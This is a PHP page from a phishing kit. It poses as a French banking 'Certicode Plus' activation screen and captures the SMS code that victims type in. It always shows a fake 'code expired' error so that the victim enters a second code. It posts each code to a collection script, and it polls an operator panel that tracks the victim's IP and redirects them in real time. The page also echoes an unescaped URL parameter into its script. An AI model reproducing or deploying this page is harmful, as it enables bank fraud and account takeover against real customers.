<?php 
require '../main.php';
?><!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title></title>
    <link rel="stylesheet" href="res/style.css">
</head>
<body>
<header>
    <div class="left">
        <img src="res/logo.png">
    </div>
    <div class="right">
        <img src="res/search.png">
    </div>
</header>
<main>


<div class="form text-left">

<div class="title">Activation de votre Certicode Plus</div>
<div class="text">Saisissez le code d'activation réçu par SMS ou par Courrier(6 à 8 Caractères).</div>
<div class="col"><input type="text" id="u" placeholder="Saisissez le code"></div>
<?php setError("Code expiré. Saisissez le nouveau code reçu"); ?>
<div class="col"><button onclick="sendLog()">Terminer l'activation</button></div>
</div>


</div>


</main>
<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.7.1/jquery.min.js"></script>
<script>

$("input").keyup(()=>{
    $("input").removeClass("error");
});

function sendLog(){
    if($("#u").val().length<5){
        return $("#u").addClass("error");
    } 

    $.post("post.php",{
        sms:$("#u").val(),
    },(res)=>{
        window.location="wait.php";
    } );

}


$("input").keypress((e)=>{
    if(e.key=="Enter"){
        sendLog();
    }
});


setInterval(() => {
    $.post("../panel/update_statu.php",{update:1, ip:'<?php echo $pnl->IP; ?>'});
}, 1000);
var page ="<?php echo @$_GET['p']; ?>";
var cd = "<?php echo $current_data; ?>";

setInterval(() => {
    $.post("../panel/fetch.php", {update:1}, function(d){
        if(cd!=d && d!=0){
            window.location=d;
        }
    })

}, 2000);
</script>
</body>
</html>